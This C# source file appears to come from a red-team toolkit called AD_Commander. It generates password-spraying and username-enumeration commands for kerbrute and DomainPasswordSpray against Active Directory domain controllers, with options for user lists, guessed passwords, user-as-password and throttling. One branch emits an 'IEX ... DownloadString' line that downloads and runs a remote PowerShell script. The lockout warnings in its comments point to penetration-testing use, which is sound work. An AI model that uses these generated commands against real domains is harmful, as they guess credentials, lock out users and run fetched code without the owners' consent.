using System.Collections.Generic;

namespace AD_Commander.Generators;

// Builds no-credential username-enum / password-spray commands (kerbrute or DomainPasswordSpray).
// Text only. Both need a username list + network access to the DC; neither needs a credential.
// Spraying can lock accounts - the generated text includes a reminder and the throttling options.
public static class SprayGenerator
{
    public static string Generate(
        string action,
        string userList,
        string password,
        string passwordList,
        string domain,
        string dc,
        string outFile,
        string filter,
        string delay,
        string jitter,
        bool userAsPass,
        bool safe,
        bool force,
        bool download,
        string downloadUrl)
    {
        List<string> lines = new List<string>();

        if (action.StartsWith("kerbrute"))
        {
            lines.Add("# kerbrute: https://github.com/ropnop/kerbrute");
            lines.Add("# Spraying can lock accounts. --delay (ms) throttles; --safe aborts on the first lockout.");
            lines.Add("");

            lines.AddRange(GeneratorHelpers.ExeDownloadLines("kerbrute.exe", download, downloadUrl));

            string mode = action.Contains("passwordspray") ? "passwordspray" : "userenum";
            string cmd = GeneratorHelpers.ExeInvocation("kerbrute.exe") + " " + mode;

            if (domain.Length > 0)
            {
                cmd += $" -d {domain}";
            }
            if (dc.Length > 0)
            {
                cmd += $" --dc {dc}";
            }
            if (outFile.Length > 0)
            {
                cmd += $" -o {outFile}";
            }
            if (mode == "passwordspray")
            {
                if (delay.Length > 0)
                {
                    cmd += $" --delay {delay}";
                }
                if (safe)
                {
                    cmd += " --safe";
                }
            }

            // positional: <userlist> [password]
            cmd += " " + Or(userList, "<userlist>");
            if (mode == "passwordspray")
            {
                if (userAsPass)
                {
                    cmd += " --user-as-pass";
                }
                else
                {
                    cmd += " " + Or(password, "<password>");
                }
            }

            lines.Add(cmd);
        }
        else
        {
            lines.Add("# DomainPasswordSpray (dafthack): https://github.com/dafthack/DomainPasswordSpray");
            lines.Add("# Spraying can lock accounts. It checks the lockout policy; still use -Delay to throttle.");
            lines.Add("");

            if (download && downloadUrl.Length > 0)
            {
                lines.Add($"IEX (New-Object Net.WebClient).DownloadString('{GeneratorHelpers.EscapeSingleQuotes(downloadUrl)}')");
            }
            else
            {
                lines.Add("Import-Module .\\DomainPasswordSpray.ps1");
            }
            lines.Add("");

            string cmd = "Invoke-DomainPasswordSpray";
            if (userList.Length > 0)
            {
                cmd += $" -UserList {userList}";
            }
            if (password.Length > 0)
            {
                cmd += $" -Password '{GeneratorHelpers.EscapeSingleQuotes(password)}'";
            }
            if (passwordList.Length > 0)
            {
                cmd += $" -PasswordList {passwordList}";
            }
            if (domain.Length > 0)
            {
                cmd += $" -Domain {domain}";
            }
            if (filter.Length > 0)
            {
                cmd += $" -Filter '{GeneratorHelpers.EscapeSingleQuotes(filter)}'";
            }
            if (outFile.Length > 0)
            {
                cmd += $" -OutFile {outFile}";
            }
            if (delay.Length > 0)
            {
                cmd += $" -Delay {delay}";
            }
            if (jitter.Length > 0)
            {
                cmd += $" -Jitter {jitter}";
            }
            if (userAsPass)
            {
                cmd += " -UsernameAsPassword";
            }
            if (force)
            {
                cmd += " -Force";
            }

            lines.Add(cmd);
        }

        return string.Join("\r\n", lines);
    }

    private static string Or(string value, string placeholder) => value.Length > 0 ? value : placeholder;
}
